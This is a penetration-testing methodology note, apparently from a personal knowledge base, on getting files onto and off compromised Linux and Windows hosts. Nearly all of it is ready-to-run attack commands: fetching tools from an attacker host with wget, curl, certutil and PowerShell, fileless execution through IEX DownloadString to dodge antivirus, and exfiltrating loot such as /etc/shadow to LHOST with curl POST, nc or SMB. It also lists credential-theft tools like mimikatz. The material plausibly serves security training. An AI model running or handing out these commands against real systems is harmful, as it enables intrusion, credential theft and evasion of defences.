---
tags: [methodology, tool]
---
# File Transfers

> Getting enumeration scripts/exploits *onto* the box and loot *off* it — on both Linux and Windows, with
> whatever tools happen to exist.
> Related: [[Foothold MOC]] · [[Reverse and Bind Shells]] · [[Linux PrivEsc MOC]] · [[Windows PrivEsc MOC]]

## The pattern: serve from Kali, pull from target
Almost every transfer is "host a file on your box, fetch it from the shell."

### Serve on your attacker box
```bash
python3 -m http.server 80                       # serve current dir over HTTP (simplest)
python3 -m http.server 8000
impacket-smbserver share . -smb2support         # SMB share (Windows loves this)
impacket-smbserver share . -smb2support -user u -password p    # authed (newer Windows needs it)
sudo systemctl start ssh                         # then scp from target if it has a client
python3 -m pyftpdlib -p 21 -w                     # anonymous writable FTP (exfil off target)
nc -lvnp 443 > loot.bin                          # receive a file via nc
```

## Pull onto a LINUX target
```bash
wget http://LHOST/linpeas.sh -O /tmp/linpeas.sh
curl http://LHOST/linpeas.sh -o /tmp/linpeas.sh
# no wget/curl? use what's there:
exec 3<>/dev/tcp/LHOST/80; echo -e "GET /f HTTP/1.0\n\n" >&3; cat <&3     # bash /dev/tcp
scp file user@target:/tmp/          # if SSH creds
# base64 copy-paste for tiny files (no network needed):
base64 -w0 file        # on Kali → paste → `echo <b64> | base64 -d > file` on target
```

## Pull onto a WINDOWS target
```powershell
# PowerShell download:
powershell -c "Invoke-WebRequest http://LHOST/nc.exe -OutFile C:\Windows\Temp\nc.exe"
powershell -c "(New-Object Net.WebClient).DownloadFile('http://LHOST/x.exe','C:\Temp\x.exe')"
# certutil (present on all Windows, AV sometimes flags it):
certutil -urlcache -f http://LHOST/x.exe x.exe
# SMB (mount the impacket share and copy):
copy \\LHOST\share\x.exe C:\Temp\x.exe
# Download + run in memory (no disk, dodges some AV):
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://LHOST/PowerUp.ps1')"
```

## Exfil loot OFF the target
```bash
# Linux → your HTTP upload server or nc:
curl -X POST -F 'f=@/etc/shadow' http://LHOST/       # if you run a receiver
nc LHOST 443 < /path/loot                             # attacker: nc -lvnp 443 > loot
# Windows → SMB write to your impacket share:
copy C:\loot.zip \\LHOST\share\
# Anything → base64 paste back for small files (keys, hashes).
```

## Which method when
- **Windows target** → default to **SMB (impacket-smbserver)** or `certutil`/`Invoke-WebRequest`. Newer Windows
  needs `-smb2support` and sometimes auth on the SMB server.
- **Linux target** → `wget`/`curl`; fall back to `/dev/tcp`, `scp`, or base64 paste.
- **No network egress / heavily firewalled** → **base64 copy-paste** through the shell always works for small
  files. For big ones, use the same port as your shell if others are filtered.
- **AV eating your binary** → transfer in-memory (`IEX ... DownloadString`), rename, or use a less-flagged
  transport (SMB vs HTTP).

## Handy targets to transfer
- Enum: `linpeas.sh`, `winPEASx64.exe`, `pspy64`, `LinEnum.sh`.
- Windows AD/priv: `nc.exe`, `PowerUp.ps1`, `SharpHound.exe`, `Rubeus.exe`, `mimikatz.exe`, `PrintSpoofer.exe`,
  `GodPotato`, `accesschk.exe`.
- Static binaries when the box lacks tools: static `nmap`, `socat`, `nc`, `chisel`. → [[Pivoting MOC]]

## Pitfalls  #rabbit-hole
- Serving on port 80 but target egress only allows 443 (or vice-versa) → nothing downloads. Match the port.
- Windows Defender deletes the file mid-download → rename, use in-memory execution, or a cleaner payload.
- `/tmp` non-writable / `noexec` → use another writable dir (`/dev/shm`, a user home), or run scripts via
  interpreter (`bash script.sh`) instead of executing directly.
- Forgetting `chmod +x` after transfer on Linux.
